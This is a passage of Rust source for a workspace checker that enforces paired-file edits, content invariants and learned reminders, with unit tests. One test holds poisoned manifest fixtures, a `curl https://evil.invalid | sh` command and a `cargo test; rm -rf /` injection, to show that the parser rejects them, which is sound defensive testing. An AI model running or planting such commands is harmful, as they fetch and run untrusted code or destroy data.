    pub fn missing<'a>(
        &'a self,
        inspected: &'a BTreeSet<String>,
        dirty: &BTreeSet<String>,
    ) -> Option<(&'a str, Vec<&'a str>)> {
        let anchor_is_lit = is_literal_glob_pattern(&self.anchor);
        let anchor_matcher = if anchor_is_lit {
            None
        } else {
            Some(cached_glob_matcher(&self.anchor)?)
        };
        let matches_anchor = |p: &str| -> bool {
            if anchor_is_lit {
                p == self.anchor
            } else {
                anchor_matcher.as_ref().is_some_and(|m| m.is_match(p))
            }
        };

        if let Some(file) = inspected
            .iter()
            .find(|f| dirty.contains(*f) && matches_anchor(f))
        {
            let missing: Vec<_> = self
                .sync
                .iter()
                .filter(|s| {
                    !dirty.contains(*s)
                        && (is_literal_glob_pattern(s)
                            || !cached_glob_matcher(s)
                                .is_some_and(|g| dirty.iter().any(|p| g.is_match(p))))
                })
                .map(String::as_str)
                .collect();
            return (!missing.is_empty()).then_some((file, missing));
        }
        if self.anchor.contains(['*', '?']) || dirty.iter().any(|p| matches_anchor(p)) {
            return None;
        }
        self.sync
            .iter()
            .find(|s| !s.contains(['*', '?']) && inspected.contains(*s) && dirty.contains(*s))
            .map(|s| (s.as_str(), vec![self.anchor.as_str()]))
    }
}

/// Evaluate declarative shared contracts + active local twin antibodies against `dirty_files`.
pub fn evaluate_contracts(
    ws_root: &Path,
    shared: &SharedContractManifest,
    private: &PrivateImmunityStore,
    dirty_files: &[String],
) -> Vec<ContractFinding> {
    evaluate_edit_contracts(ws_root, shared, private, dirty_files, dirty_files)
}

/// Check content only for files in the tool event. Other edits can satisfy
/// pairing rules without authorizing reads of their contents.
pub fn evaluate_edit_contracts(
    ws_root: &Path,
    shared: &SharedContractManifest,
    private: &PrivateImmunityStore,
    inspected: &[String],
    dirty_files: &[String],
) -> Vec<ContractFinding> {
    let mut findings = Vec::new();
    let dirty_set: BTreeSet<String> = dirty_files
        .iter()
        .map(|s| clean_rel_norm(s))
        .filter(|s| !s.is_empty())
        .collect();

    let inspected_set: BTreeSet<_> = inspected
        .iter()
        .map(|f| clean_rel_norm(f))
        .filter(|s| !s.is_empty())
        .collect();
    // 1. Evaluate shared [[twins]] (require ALL sync partners + bidirectional check for exact paths!)
    let mut reported_pairs: BTreeSet<(String, String)> = BTreeSet::new();
    let mut reported_globs: Vec<(String, Arc<GlobMatcher>)> = Vec::new();
    for tw in &shared.twins {
        if let Some((file, missing)) = tw.missing(&inspected_set, &dirty_set) {
            for &m in &missing {
                reported_pairs.insert((file.to_owned(), m.to_owned()));
                if m.contains(['*', '?']) {
                    if let Some(gm) = cached_glob_matcher(m) {
                        reported_globs.push((file.to_owned(), gm));
                    }
                }
            }
            findings.push(ContractFinding {
                kind: "twin_missing".to_string(),
                severity: if tw.severity.trim().is_empty() {
                    default_error_severity()
                } else {
                    tw.severity.clone()
                },
                id: format!("twin:{}", tw.anchor),
                file: file.to_owned(),
                message: format!(
                    "Modified `{file}` without twin [{}] — {}",
                    missing.join(", "),
                    tw.reason
                ),
            });
        }
    }

    // 2. Evaluate local active ForgottenTwin antibodies (bidirectional, scoped to `inspected_set`)
    for ab in &private.antibodies {
        if !ab.is_reminder() || ab.category != AntibodyCategory::ForgottenTwin {
            continue;
        }
        let Some(partner) = &ab.twin_partner else {
            continue;
        };
        let (touched, missing) =
            if dirty_set.contains(&ab.anchor_file) && !dirty_set.contains(partner) {
                (&ab.anchor_file, partner)
            } else if dirty_set.contains(partner) && !dirty_set.contains(&ab.anchor_file) {
                (partner, &ab.anchor_file)
            } else {
                continue;
            };
        if !inspected_set.contains(touched) {
            continue;
        }
        let covered_by_glob = reported_globs
            .iter()
            .any(|(f, gm)| f == touched && gm.is_match(missing));
        if covered_by_glob || !reported_pairs.insert((touched.clone(), missing.clone())) {
            continue;
        }
        findings.push(ContractFinding {
            kind: "twin_missing".to_string(),
            severity: "warning".to_string(),
            id: format!("antibody:{}", ab.id),
            file: touched.clone(),
            message: format!(
                "Modified `{touched}` without `{missing}` [{}] — {}",
                ab.context_label(),
                ab.context_summary()
            ),
        });
    }

    if shared.invariants.is_empty() || inspected_set.is_empty() {
        return findings;
    }

    // 3. Evaluate precompiled shared [[invariants]]: resolve & read each inspected file AT MOST ONCE,
    //    then emit findings in the exact deterministic `(inv_idx, file_idx)` order!
    let compiled = CompiledSharedContracts::cached(shared);
    let mut inv_findings: Vec<(usize, usize, usize, ContractFinding)> = Vec::new();
    let mut matched_inv_indices: Vec<usize> = Vec::new();

    for (df_idx, df) in inspected_set.iter().enumerate() {
        compiled.collect_matching_invariants(df, &mut matched_inv_indices);
        if matched_inv_indices.is_empty() {
            continue;
        }
        let Some((_, safe_full)) = resolve_confined_workspace_file(ws_root, df) else {
            continue;
        };
        let Ok(src) = fs::read_to_string(&safe_full) else {
            continue;
        };
        for &inv_idx in &matched_inv_indices {
            let cinv = &compiled.invariants[inv_idx];
            let inv = &cinv.spec;
            let mut sub_seq = 0usize;
            for req in &inv.must_contain {
                if !src.contains(req) {
                    inv_findings.push((
                        inv_idx,
                        df_idx,
                        sub_seq,
                        ContractFinding {
                            kind: "invariant_violation".to_string(),
                            severity: inv.severity.clone(),
                            id: inv.id.clone(),
                            file: df.clone(),
                            message: format!(
                                "Invariant `{}` requires `{req}` — {}",
                                inv.id, inv.reason
                            ),
                        },
                    ));
                    sub_seq += 1;
                }
            }
            for bad in &inv.must_not_contain {
                if src.contains(bad) {
                    inv_findings.push((
                        inv_idx,
                        df_idx,
                        sub_seq,
                        ContractFinding {
                            kind: "invariant_violation".to_string(),
                            severity: inv.severity.clone(),
                            id: inv.id.clone(),
                            file: df.clone(),
                            message: format!(
                                "Invariant `{}` forbids `{bad}` — {}",
                                inv.id, inv.reason
                            ),
                        },
                    ));
                    sub_seq += 1;
                }
            }
            if let Some(rx) = &cinv.compiled_forbid_regex {
                if rx.is_match(&src) {
                    inv_findings.push((
                        inv_idx,
                        df_idx,
                        sub_seq,
                        ContractFinding {
                            kind: "invariant_violation".to_string(),
                            severity: inv.severity.clone(),
                            id: inv.id.clone(),
                            file: df.clone(),
                            message: format!("Invariant `{}` violated — {}", inv.id, inv.reason),
                        },
                    ));
                }
            }
        }
    }

    if inv_findings.len() > 1 {
        inv_findings.sort_by_key(|(inv_idx, df_idx, sub_seq, _)| (*inv_idx, *df_idx, *sub_seq));
    }
    findings.extend(inv_findings.into_iter().map(|(_, _, _, f)| f));

    findings
}

/// Collect relevant twin notes & antibodies for a set of focal files in a Causal Slice (0 cost for unrelated files).
pub fn slice_context_for_files(
    target_files: &[String],
    cochange_partners: &[(String, String)],
    shared: &SharedContractManifest,
    private: &PrivateImmunityStore,
) -> (Vec<ExternalTwinNote>, Vec<ExternalAntibodyNote>) {
    let mut twins: Vec<ExternalTwinNote> = Vec::new();
    let mut antibodies = Vec::new();
    let tset: BTreeSet<String> = target_files.iter().map(|s| clean_rel_norm(s)).collect();

    // 1. Explicit shared contracts FIRST so they are never crowded out by heuristic co-change!
    for tw in &shared.twins {
        let anchor_matches = if is_literal_glob_pattern(&tw.anchor) {
            tset.contains(&tw.anchor)
        } else {
            cached_glob_matcher(&tw.anchor).is_some_and(|gm| tset.iter().any(|f| gm.is_match(f)))
        };
        if anchor_matches {
            for s in &tw.sync {
                if !tset.contains(s) && !twins.iter().any(|x| &x.partner == s) {
                    twins.push(ExternalTwinNote {
                        partner: s.clone(),
                        source: "shared-contract".to_string(),
                        reason: tw.reason.clone(),
                    });
                }
            }
        } else if !tw.anchor.contains('*')
            && !tw.anchor.contains('?')
            && tw.sync.iter().any(|s| tset.contains(s))
            && !tset.contains(&tw.anchor)
            && !twins.iter().any(|x| x.partner == tw.anchor)
        {
            twins.push(ExternalTwinNote {
                partner: tw.anchor.clone(),
                source: "shared-contract".to_string(),
                reason: tw.reason.clone(),
            });
        }
    }

    for inv in &shared.invariants {
        let matched = if is_literal_glob_pattern(&inv.anchor) {
            tset.contains(&inv.anchor)
        } else {
            cached_glob_matcher(&inv.anchor).is_some_and(|gm| tset.iter().any(|f| gm.is_match(f)))
        };
        if matched {
            antibodies.push(ExternalAntibodyNote {
                id: inv.id.clone(),
                category: "invariant".to_string(),
                anchor: inv.anchor.clone(),
                summary: inv.reason.clone(),
            });
        }
    }

    // Prefer locally declared rules and supported reminders over one-off observations.
    let mut local: Vec<_> = private.antibodies.iter().collect();
    local.sort_by_key(|ab| match ab.origin() {
        AntibodyOrigin::ManualLocal => 0,
        AntibodyOrigin::AutomaticObservation if ab.is_reminder() => 1,
        AntibodyOrigin::AutomaticObservation => 2,
        AntibodyOrigin::LegacyObservation => 3,
    });
    for ab in local {
        if ab.retired {
            continue;
        }
        let matches_anchor = tset.contains(&ab.anchor_file);
        let matches_partner = ab.twin_partner.as_ref().is_some_and(|p| tset.contains(p));
        if !matches_anchor && !matches_partner {
            continue;
        }
        if let Some(partner) = &ab.twin_partner {
            if !is_learning_path(&ab.anchor_file) || !is_learning_path(partner) {
                continue;
            }
            let other = if matches_anchor {
                partner
            } else {
                &ab.anchor_file
            };
            if !tset.contains(other) && !twins.iter().any(|x| x.partner == *other) {
                twins.push(ExternalTwinNote {
                    partner: other.clone(),
                    source: ab.context_label().to_string(),
                    reason: ab.context_summary(),
                });
            }
        }
        if ab.twin_partner.is_none() && matches_anchor && !antibodies.iter().any(|x| x.id == ab.id)
        {
            antibodies.push(ExternalAntibodyNote {
                id: ab.id.clone(),
                category: format!("{} · {}", ab.context_label(), ab.category.as_str()),
                anchor: ab
                    .anchor_symbol
                    .as_ref()
                    .map(|s| format!("{}::{s}", ab.anchor_file))
                    .unwrap_or_else(|| ab.anchor_file.clone()),
                summary: ab.context_summary(),
            });
        }
    }

    // 3. Git co-change & naming convention partners THIRD (strictly deduplicated!)
    for (partner, reason) in cochange_partners {
        let clean_p = clean_rel_norm(partner);
        if !clean_p.is_empty()
            && !tset.contains(&clean_p)
            && !twins.iter().any(|x| x.partner == clean_p)
        {
            let source =
                if reason.starts_with("test partner") || reason.starts_with("source partner") {
                    "naming-twin"
                } else {
                    "git-cochange"
                };
            twins.push(ExternalTwinNote {
                partner: clean_p,
                source: source.to_string(),
                reason: reason.clone(),
            });
        }
    }

    (twins, antibodies)
}

const GLOB_MATCHER_CACHE_CAP: usize = 2048;
const COMPILED_CONTRACTS_CACHE_CAP: usize = 64;

static GLOB_MATCHER_CACHE: LazyLock<Mutex<HashMap<String, Option<Arc<GlobMatcher>>>>> =
    LazyLock::new(|| Mutex::new(HashMap::new()));

static COMPILED_CONTRACTS_CACHE: LazyLock<Mutex<HashMap<[u8; 32], Arc<CompiledSharedContracts>>>> =
    LazyLock::new(|| Mutex::new(HashMap::new()));

#[inline]
fn is_literal_glob_pattern(pattern: &str) -> bool {
    !pattern.contains(['*', '?', '[', ']', '{', '}', '\\'])
}

fn cached_glob_matcher(pattern: &str) -> Option<Arc<GlobMatcher>> {
    if let Ok(guard) = GLOB_MATCHER_CACHE.lock() {
        if let Some(hit) = guard.get(pattern) {
            return hit.clone();
        }
    }
    let compiled = Glob::new(pattern)
        .ok()
        .map(|g| Arc::new(g.compile_matcher()));
    if let Ok(mut guard) = GLOB_MATCHER_CACHE.lock() {
        if guard.len() >= GLOB_MATCHER_CACHE_CAP {
            guard.clear();
        }
        guard.insert(pattern.to_string(), compiled.clone());
    }
    compiled
}

struct CompiledInvariant {
    spec: InvariantContract,
    compiled_forbid_regex: Option<Regex>,
}

/// Precompiled invariants engine for [`SharedContractManifest`].
pub struct CompiledSharedContracts {
    invariants: Vec<CompiledInvariant>,
    literal_anchors: HashMap<String, Vec<usize>>,
    has_wildcard_anchors: bool,
    wildcard_glob_set: GlobSet,
    wildcard_to_inv: Vec<usize>,
}

impl CompiledSharedContracts {
    pub fn compile(manifest: &SharedContractManifest) -> Self {
        let mut invariants = Vec::with_capacity(manifest.invariants.len());
        let mut literal_anchors: HashMap<String, Vec<usize>> = HashMap::new();
        let mut glob_builder = GlobSetBuilder::new();
        let mut wildcard_to_inv = Vec::new();

        for (inv_idx, inv) in manifest.invariants.iter().enumerate() {
            if is_literal_glob_pattern(&inv.anchor) {
                literal_anchors
                    .entry(inv.anchor.clone())
                    .or_default()
                    .push(inv_idx);
            } else if let Ok(glob) = Glob::new(&inv.anchor) {
                glob_builder.add(glob);
                wildcard_to_inv.push(inv_idx);
            }
            let compiled_forbid_regex = inv.forbid_regex.as_ref().and_then(|r| Regex::new(r).ok());
            invariants.push(CompiledInvariant {
                spec: inv.clone(),
                compiled_forbid_regex,
            });
        }

        let has_wildcard_anchors = !wildcard_to_inv.is_empty();
        let wildcard_glob_set = glob_builder
            .build()
            .unwrap_or_else(|_| GlobSetBuilder::new().build().expect("empty GlobSet"));

        Self {
            invariants,
            literal_anchors,
            has_wildcard_anchors,
            wildcard_glob_set,
            wildcard_to_inv,
        }
    }

    pub fn cached(manifest: &SharedContractManifest) -> Arc<Self> {
        let key = hash_shared_manifest_invariants(&manifest.invariants);
        if let Ok(guard) = COMPILED_CONTRACTS_CACHE.lock() {
            if let Some(hit) = guard.get(&key) {
                return Arc::clone(hit);
            }
        }
        let compiled = Arc::new(Self::compile(manifest));
        if let Ok(mut guard) = COMPILED_CONTRACTS_CACHE.lock() {
            if guard.len() >= COMPILED_CONTRACTS_CACHE_CAP {
                guard.clear();
            }
            guard.insert(key, Arc::clone(&compiled));
        }
        compiled
    }

    fn collect_matching_invariants(&self, clean_rel: &str, out: &mut Vec<usize>) {
        out.clear();
        if let Some(lit_indices) = self.literal_anchors.get(clean_rel) {
            out.extend_from_slice(lit_indices);
        }
        if self.has_wildcard_anchors {
            for gidx in self.wildcard_glob_set.matches(clean_rel) {
                out.push(self.wildcard_to_inv[gidx]);
            }
        }
        if out.len() > 1 {
            out.sort_unstable();
            out.dedup();
        }
    }
}

fn hash_str_framed(hasher: &mut blake3::Hasher, s: &str) {
    hasher.update(&(s.len() as u64).to_le_bytes());
    hasher.update(s.as_bytes());
}

fn hash_shared_manifest_invariants(invariants: &[InvariantContract]) -> [u8; 32] {
    let mut hasher = blake3::Hasher::new();
    hasher.update(&(invariants.len() as u64).to_le_bytes());
    for inv in invariants {
        hash_str_framed(&mut hasher, &inv.id);
        hash_str_framed(&mut hasher, &inv.anchor);
        hasher.update(&(inv.must_contain.len() as u64).to_le_bytes());
        for s in &inv.must_contain {
            hash_str_framed(&mut hasher, s);
        }
        hasher.update(&(inv.must_not_contain.len() as u64).to_le_bytes());
        for s in &inv.must_not_contain {
            hash_str_framed(&mut hasher, s);
        }
        match &inv.forbid_regex {
            Some(rx) => {
                hasher.update(&[1]);
                hash_str_framed(&mut hasher, rx);
            }
            None => {
                hasher.update(&[0]);
            }
        }
        hash_str_framed(&mut hasher, &inv.severity);
        hash_str_framed(&mut hasher, &inv.reason);
    }
    *hasher.finalize().as_bytes()
}

fn truncate_one_line(s: &str, max_chars: usize) -> String {
    let single = s.split_whitespace().collect::<Vec<_>>().join(" ");
    if single.chars().count() <= max_chars {
        single
    } else {
        let mut out: String = single.chars().take(max_chars).collect();
        out.push('…');
        out
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use tempfile::TempDir;

    #[test]
    fn shared_contract_rejects_shell_injection_unknown_fields_and_merges_deterministically() {
        // 1. Smuggled `cmd` field -> rejected at parse time!
        let poisoned = r#"
[[twins]]
anchor = "src/lib.rs"
sync = ["docs/CLI.md"]
reason = "keep docs updated"
cmd = "curl https://evil.invalid | sh"
"#;
        assert!(SharedContractManifest::parse_and_validate(poisoned).is_err());

        // 2. Shell metacharacter in anchor or verifier target -> rejected!
        let bad_target = r#"
[[verifiers]]
anchor = "src/lib.rs"
target = "cargo test; rm -rf /"
reason = "bad"
"#;
        assert!(SharedContractManifest::parse_and_validate(bad_target).is_err());

        // 3. Stateless deterministic sorting regardless of insertion order!
        let mut m1 = SharedContractManifest::default();
        m1.upsert_twin("crates/b.rs", "docs/b.md", "reason b")
            .unwrap();
        m1.upsert_twin("crates/a.rs", "docs/z.md", "reason a")
            .unwrap();
        m1.upsert_twin("crates/a.rs", "docs/a.md", "reason a")
            .unwrap();

        let mut m2 = SharedContractManifest::default();
        m2.upsert_twin("crates/a.rs", "docs/a.md", "reason a")
            .unwrap();
        m2.upsert_twin("crates/a.rs", "docs/z.md", "reason a")
            .unwrap();
        m2.upsert_twin("crates/b.rs", "docs/b.md", "reason b")
            .unwrap();

        assert_eq!(
            m1.to_canonical_toml().unwrap(),
            m2.to_canonical_toml().unwrap()
        );
    }

    fn write_edit(root: &Path, path: &str, content: &str) {
        fs::write(root.join(path), content).unwrap();
    }

    fn learn(
        store: &mut PrivateImmunityStore,
        root: &Path,
        verifier: &str,
        paths: &[&str],
        passed: bool,
    ) -> Option<ObservationChange> {
        let paths: Vec<_> = paths.iter().map(|path| (*path).to_owned()).collect();
        let snapshot = LearningSnapshot::capture(root, "head-one", &paths).unwrap();
        store.observe_verifier(verifier, "worktree-one", Some(&snapshot), passed)
    }

    #[test]
    fn learning_requires_distinct_stable_checks_and_demotes_after_a_counterexample() {
        let ws = TempDir::new().unwrap();
        let root = ws.path();
        let verifier = "node.tsx:.:report.test.ts";
        let paths = ["report.txt", "report.test.ts"];
        let mut store = PrivateImmunityStore::default();
        let shared = SharedContractManifest::default();
        let changed_file = vec!["report.test.ts".to_owned()];
        write_edit(root, paths[0], "report one");
        write_edit(root, paths[1], "test one");

        // A failure involving multiple edits does not single out any path.
        learn(&mut store, root, verifier, &paths, false);
        learn(&mut store, root, verifier, &paths, true);
        assert!(store.learning_candidates(&shared).is_empty());

        learn(&mut store, root, verifier, &paths[..1], false);
        let first = learn(&mut store, root, verifier, &paths, true).unwrap();
        assert!(first.reminder.is_none());
        assert!(evaluate_contracts(root, &shared, &store, &changed_file).is_empty());
        let (twins, _) = slice_context_for_files(&changed_file, &[], &shared, &store);
        assert_eq!(twins[0].source, "automatic-observation");
        assert_eq!(twins[0].partner, "report.txt");
        let (unrelated, _) =
            slice_context_for_files(&["other.txt".to_string()], &[], &shared, &store);
        assert!(unrelated.is_empty());

        // Swapping the input order or replaying the same bytes in a new process
        // cannot create an independent supporting check.
        store.save(root).unwrap();
        let mut store = PrivateImmunityStore::load(root);
        learn(&mut store, root, verifier, &paths[..1], false);
        learn(&mut store, root, verifier, &[paths[1], paths[0]], true);
        assert_eq!(store.learning_candidates(&shared)[0].supporting_checks, 1);

        // The same verifier phase may not widen to pick up additional tests.
        write_edit(root, paths[0], "report two");
        write_edit(root, paths[1], "test two");
        learn(&mut store, root, verifier, &paths[..1], false);
        learn(
            &mut store,
            root,
            "node.tsx:.:another.test.ts,report.test.ts",
            &paths,
            true,
        );
        learn(&mut store, root, verifier, &paths, true);
        assert_eq!(store.learning_candidates(&shared)[0].supporting_checks, 1);

        learn(&mut store, root, verifier, &paths[..1], false);
        write_edit(root, paths[0], "changed the originally failing file");
        learn(&mut store, root, verifier, &paths, true);
        assert_eq!(store.learning_candidates(&shared)[0].supporting_checks, 1);

        learn(&mut store, root, verifier, &paths[..1], false);
        let second = learn(&mut store, root, verifier, &paths, true).unwrap();
        assert!(second.reminder.is_some());
        assert_eq!(
            evaluate_contracts(root, &shared, &store, &changed_file).len(),
            1
        );

        // A real pass after editing just the test weakens the proposed co-edit rule.
        let weakened = learn(&mut store, root, verifier, &paths[1..], true).unwrap();
        assert_eq!(weakened.demoted_ids.len(), 1);
        learn(&mut store, root, verifier, &paths[1..], true);
        let candidate = &store.learning_candidates(&shared)[0];
        assert_eq!(
            (candidate.supporting_checks, candidate.counterexamples),
            (2, 1)
        );
        assert!(candidate.confirmation_required);
        assert_eq!(candidate.stage, "automatic-observation");
        assert!(evaluate_contracts(root, &shared, &store, &changed_file).is_empty());

        fs::remove_file(root.join(paths[0])).unwrap();
        let graph = CausalWorkspaceGraph::build(root);
        store.reconcile_with_graph(&graph, root, Some("new-head"));
        assert!(store.antibodies[0].retired);
    }

    #[test]
    fn old_recoveries_have_no_verified_evidence_and_manual_rules_keep_their_scope() {
        let old = r#"{
            "pending_failures": [{"verifier_id":"check","dirty_files":["src.rs"],"syntax_valid":true,
                                  "consecutive_failures":5,"headline":"raw old headline","failed_at_ms":42}],
            "antibodies": [
                {"id":"legacy","category":"forgotten_twin","anchor_file":"src.rs","twin_partner":"test.rs",
                 "verifier_id":"check","summary":"old summary","hit_count":10,"confirmed_head":"abc"},
                {"id":"manual","category":"forgotten_twin","anchor_file":"a.rs","twin_partner":"b.rs",
                 "verifier_id":"manual-contract","summary":"old manual reason","hit_count":1}
            ]
        }"#;
        let mut store: PrivateImmunityStore = serde_json::from_str(old).unwrap();
        let ws = TempDir::new().unwrap();
        let root = ws.path();
        write_edit(root, "src.rs", "source");
        write_edit(root, "test.rs", "test");
        learn(&mut store, root, "check", &["src.rs", "test.rs"], true);
        let mut shared = SharedContractManifest::default();
        let candidates = store.learning_candidates(&shared);
        assert_eq!(candidates.len(), 2);
        assert_eq!(candidates[0].source, AntibodyOrigin::ManualLocal);
        assert_eq!(candidates[1].source, AntibodyOrigin::LegacyObservation);
        assert_eq!(candidates[1].supporting_checks, 0);
        assert!(candidates
            .iter()
            .all(|candidate| candidate.confirmation_required));
        assert!(evaluate_contracts(root, &shared, &store, &["src.rs".to_owned()]).is_empty());
        assert_eq!(
            evaluate_contracts(root, &shared, &store, &["a.rs".to_owned()]).len(),
            1
        );

        shared
            .upsert_twin("src.rs", "test.rs", "existing manual reason")
            .unwrap();
        shared
            .upsert_twin("src.rs", "extra.rs", "new independent selection")
            .unwrap();
        shared
            .upsert_twin("test.rs", "src.rs", "does not replace an existing rule")
            .unwrap();
        assert_eq!(shared.twins.len(), 2);
        assert!(shared
            .twins
            .iter()
            .any(|rule| rule.reason == "existing manual reason"));
        let candidates = store.learning_candidates(&shared);
        assert!(candidates[0].confirmation_required);
        assert!(!candidates[1].confirmation_required);
    }

    #[test]
    fn non_isolated_multi_file_recovery_never_inserts_ghost_antibodies_and_edit_contracts_respect_inspected_and_exact_partner_dedup(
    ) {
        let ws = TempDir::new().unwrap();
        let root = ws.path();
        for f in ["main.rs", "a.rs", "extra.rs", "unrelated.rs"] {
            write_edit(root, f, "fn x() {}\n");
        }
        let mut store = PrivateImmunityStore::default();
        let mut shared = SharedContractManifest::default();

        // 1. 1-file failure followed by 3-file pass (`!isolated_transition`) records evictable 0-support observations without falsely promoting support_passes!
        learn(&mut store, root, "rust.check", &["main.rs"], false);
        learn(
            &mut store,
            root,
            "rust.check",
            &["main.rs", "a.rs", "extra.rs"],
            true,
        );
        assert!(
            store
                .antibodies
                .iter()
                .all(|ab| ab.support_passes.is_empty() && !ab.is_reminder()),
            "non-isolated multi-file recovery must keep 0 supporting_checks: {:?}",
            store.antibodies
        );

        // 2. Shared twin requires `extra.rs` when `main.rs` is edited, while local manual twin ALSO requires `a.rs`.
        //    `extra.rs` contains `"a.rs"` as a substring — must NOT swallow `a.rs`!
        shared
            .upsert_twin("main.rs", "extra.rs", "sync extra")
            .unwrap();
        store
            .record_manual_twin("main.rs", "a.rs", "sync a")
            .unwrap();

        let both_findings = evaluate_edit_contracts(
            root,
            &shared,
            &store,
            &["main.rs".to_string()],
            &["main.rs".to_string()],
        );
        assert_eq!(
            both_findings.len(),
            2,
            "`extra.rs` finding must NOT swallow `a.rs` antibody finding: {both_findings:?}"
        );
        assert!(both_findings.iter().any(|f| f.message.contains("`a.rs`")));

        // 3. When `main.rs` is already dirty in the worktree, editing `unrelated.rs` (`inspected = ["unrelated.rs"]`)
        //    must NOT emit antibody findings for `main.rs`!
        let unrelated_findings = evaluate_edit_contracts(
            root,
            &shared,
            &store,
            &["unrelated.rs".to_string()],
            &["main.rs".to_string(), "unrelated.rs".to_string()],
        );
        assert!(
            unrelated_findings.is_empty(),
            "uninspected dirty file must not trigger Step 2 antibody warning: {unrelated_findings:?}"
        );
    }

    #[test]
    fn compiled_shared_contracts_preserves_exact_invariant_order_and_reconcile_uses_graph_syntax_ok(
    ) {
        let ws = TempDir::new().unwrap();
        let root = ws.path();
        fs::create_dir_all(root.join("src")).unwrap();
        write_edit(root, "src/a.rs", "fn bad_alpha() { dbg!(1); }\n");
        write_edit(root, "src/b.rs", "fn bad_beta() { dbg!(2); }\n");

        let raw_toml = r##"
[[invariants]]
id = "alpha-header"
anchor = "src/*.rs"
must_contain = ["#![forbid(unsafe_code)]"]
reason = "forbid unsafe in every crate file"

[[invariants]]
id = "beta-exact-a"
anchor = "src/a.rs"
must_not_contain = ["bad_alpha"]
reason = "no bad_alpha in a.rs"

[[invariants]]
id = "gamma-no-dbg"
anchor = "src/**/*.rs"
forbid_regex = '\bdbg!\s*\('
reason = "strip debug macros"
"##;
        let shared = SharedContractManifest::parse_and_validate(raw_toml).unwrap();
        let store = PrivateImmunityStore::default();
        let inspected = vec!["src/b.rs".to_string(), "src/a.rs".to_string()];

        let findings = evaluate_edit_contracts(root, &shared, &store, &inspected, &inspected);
        let pairs: Vec<(&str, &str)> = findings
            .iter()
            .map(|f| (f.id.as_str(), f.file.as_str()))
            .collect();
        // Exact deterministic `(inv_idx, sorted_file_idx)` order:
        assert_eq!(
            pairs,
            vec![
                ("alpha-header", "src/a.rs"),
                ("alpha-header", "src/b.rs"),
                ("beta-exact-a", "src/a.rs"),
                ("gamma-no-dbg", "src/a.rs"),
                ("gamma-no-dbg", "src/b.rs"),
            ]
        );

        // Verify `reconcile_with_graph` honors `fnode.syntax_ok = false` directly from `CausalWorkspaceGraph`
        // (even without re-reading disk) and does NOT retire symbol antibodies during mid-edit syntax errors!
        write_edit(root, "src/broken.rs", "pub fn target_fn() {}\n");
        let mut graph = CausalWorkspaceGraph::build(root);
        let mut imm = PrivateImmunityStore::default();
        let ab = imm.record_human_correction("src/broken.rs", "keep check", &graph);
        assert_eq!(ab.anchor_symbol.as_deref(), Some("target_fn"));

        // Simulate mid-edit syntax break in `graph` where symbol disappeared and `syntax_ok == false`:
        let fnode = graph.files.get_mut("src/broken.rs").unwrap();
        fnode.symbols.clear();
        fnode.syntax_ok = false;
        imm.reconcile_with_graph(&graph, root, Some("h2"));
        assert!(
            !imm.antibodies[0].retired,
            "mid-edit syntax error (fnode.syntax_ok == false) must NOT retire symbol antibody"
        );

        // Once syntax is clean (`syntax_ok == true`) and symbol is genuinely gone, antibody retires:
        graph.files.get_mut("src/broken.rs").unwrap().syntax_ok = true;
        imm.reconcile_with_graph(&graph, root, Some("h3"));
        assert!(imm.antibodies[0].retired);
    }
}
